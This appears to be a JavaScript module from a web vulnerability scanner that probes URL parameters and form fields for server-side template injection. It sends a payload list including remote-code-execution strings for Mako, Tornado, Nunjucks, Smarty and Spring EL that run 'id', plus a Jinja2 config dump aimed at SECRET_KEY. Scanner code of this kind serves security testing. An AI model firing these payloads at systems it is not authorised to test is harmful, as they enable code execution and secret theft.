const { fetchPage, makeResult, logRequest } = require('./utils');

async function scanSSTI(targetUrl, crawlData) {
    const results = [];
    results._requestLog = [];
    const parsed = new URL(targetUrl);
    const params = [...parsed.searchParams.entries()];
    const allKeys = new Set(params.map(([k]) => k));
    if (crawlData && crawlData.params) crawlData.params.forEach(p => allKeys.add(p));

    if (allKeys.size === 0) {
        results.push(makeResult('ssti', 'No params to test', 'info', 'Add ?param=value to test SSTI.'));
        return results;
    }

    const marker = 'bh7probe';
    const payloads = [
        // Jinja2 / Twig / Django
        { p: '{{7*7}}', n: 'Jinja2/Twig {{7*7}}', sig: '49' },
        { p: '{{7*\'7\'}}', n: 'Jinja2 {{7*\'7\'}}', sig: '7777777' },
        { p: '${7*7}', n: 'Freemarker ${7*7}', sig: '49' },
        { p: '#{7*7}', n: 'Ruby ERB #{7*7}', sig: '49' },
        { p: '<%= 7*7 %>', n: 'ERB <%= 7*7 %>', sig: '49' },
        { p: '{{config}}', n: 'Jinja2 config dump', sig: 'SECRET_KEY' },
        { p: '{{config.__class__}}', n: 'Jinja2 class access', sig: 'class' },
        { p: '{{self.__init__.__globals__}}', n: 'Jinja2 globals', sig: '__builtins__' },
        { p: '${T(java.lang.Runtime).getRuntime()}', n: 'Spring EL Runtime', sig: 'Runtime' },
        { p: '*{T(java.lang.Runtime).getRuntime()}', n: 'Thymeleaf RCE', sig: 'Runtime' },
        // Smarty
        { p: '{php}echo "' + marker + '";{/php}', n: 'Smarty PHP', sig: marker },
        { p: '{system("id")}', n: 'Smarty system()', sig: 'uid=' },
        // Pebble
        { p: '{% set x = 7*7 %}{{x}}', n: 'Pebble set', sig: '49' },
        // Mako
        { p: '${7*7}', n: 'Mako ${7*7}', sig: '49' },
        { p: '<% import os %>${os.popen("id").read()}', n: 'Mako RCE', sig: 'uid=' },
        // Velocity
        { p: '#set($x=7*7)${x}', n: 'Velocity', sig: '49' },
        // Handlebars / Mustache
        { p: '{{constructor.constructor("return this")()}}', n: 'Handlebars proto', sig: '[object' },
        // Nunjucks
        { p: '{{range.constructor("return global.process.mainModule.require(\'child_process\').execSync(\'id\')")()}}', n: 'Nunjucks RCE', sig: 'uid=' },
        // Polyglot
        { p: '${{<%[%\'"}}%\\.', n: 'SSTI Polyglot Probe', sig: null },
        // Error-based detection
        { p: '{{invalid.syntax.here}}', n: 'Error probe', sig: null },
        { p: '${invalid}', n: 'Freemarker error', sig: null },
        // Tornado
        { p: '{% import os %}{{os.popen("id").read()}}', n: 'Tornado RCE', sig: 'uid=' },
    ];

    const errorSigs = [
        /TemplateSyntaxError/i, /UndefinedError/i, /Jinja2/i, /Twig/i,
        /Smarty/i, /freemarker/i, /velocity/i, /pebble/i,
        /mako/i, /ERB/i, /Handlebars/i, /Nunjucks/i,
        /template.*error/i, /render.*error/i, /parse.*error/i,
        /nunjucks/i, /mustache/i, /liquid/i
    ];

    // Get baseline response for comparison
    let baselineBody = '';
    try {
        const baseRes = await fetchPage(targetUrl);
        baselineBody = typeof baseRes.data === 'string' ? baseRes.data : '';
    } catch {}

    for (const key of allKeys) {
        let foundComputed = 0;
        let foundCritical = false;
        for (const { p, n, sig } of payloads) {
            try {
                const testUrl = new URL(targetUrl);
                testUrl.searchParams.set(key, p);
                const res = await fetchPage(testUrl.toString(), { timeout: 8000 });
                results._requestLog.push(logRequest('GET', testUrl.toString(), res.status, res._elapsed, `ssti:${n}`));
                const body = typeof res.data === 'string' ? res.data : '';

                // Ignore if response matches baseline or is a known SPA artifact
                if (body === baselineBody || /window\.__INITIAL_STATE__|canonical|react-root|spa-shell/i.test(body)) continue;

                // Check for computed output, require at least two different outputs
                if (sig && body.includes(sig)) {
                    foundComputed++;
                    if (sig !== '49' && sig !== '7777777') foundCritical = true;
                }

                // Check for template errors (indicates template engine processes input)
                if (!sig) {
                    for (const errSig of errorSigs) {
                        if (errSig.test(body)) {
                            results.push(makeResult('ssti', `SSTI Error: ${key} (${n})`, 'high',
                                `Template engine error triggered: ${errSig.source}`,
                                { parameter: key, payload: n }));
                            break;
                        }
                    }
                }
            } catch { }
        }
        // Only report if multiple computed outputs or a critical signature is found
        if (foundComputed > 1 || foundCritical) {
            results.push(makeResult('ssti', `SSTI: ${key}`, foundCritical ? 'critical' : 'high',
                `Multiple template computations detected (${foundComputed}).`, { parameter: key }));
        }
    }

    // Test forms for SSTI
    if (crawlData && crawlData.forms) {
        for (const form of crawlData.forms.slice(0, 5)) {
            for (const inp of form.inputs) {
                if (['submit', 'button', 'image', 'file', 'hidden'].includes(inp.type)) continue;
                for (const { p, n, sig } of payloads.slice(0, 5)) {
                    try {
                        const data = {};
                        form.inputs.forEach(i => { data[i.name] = i.value || 'test'; });
                        data[inp.name] = p;
                        const method = form.method || 'GET';
                        let res;
                        if (method === 'POST') {
                            res = await fetchPage(form.action, { method: 'POST', data, timeout: 8000 });
                        } else {
                            const testUrl = new URL(form.action);
                            Object.entries(data).forEach(([k, v]) => testUrl.searchParams.set(k, v));
                            res = await fetchPage(testUrl.toString(), { timeout: 8000 });
                        }
                        results._requestLog.push(logRequest(method, form.action, res.status, res._elapsed, `ssti-form:${n}`));
                        const body = typeof res.data === 'string' ? res.data : '';
                        if (sig && body.includes(sig)) {
                            results.push(makeResult('ssti', `Form SSTI: ${inp.name} (${n})`, 'critical',
                                `Template injection via form field "${inp.name}" at ${form.action}.`,
                                { field: inp.name, payload: n, formAction: form.action }));
                        }
                    } catch { }
                }
            }
        }
    }

    if (results.filter(r => r.severity !== 'info').length === 0) {
        results.push(makeResult('ssti', `No SSTI in ${allKeys.size} param(s)`, 'info', `Tested ${payloads.length} payloads.`));
    }
    return results;
}

module.exports = { scanSSTI };
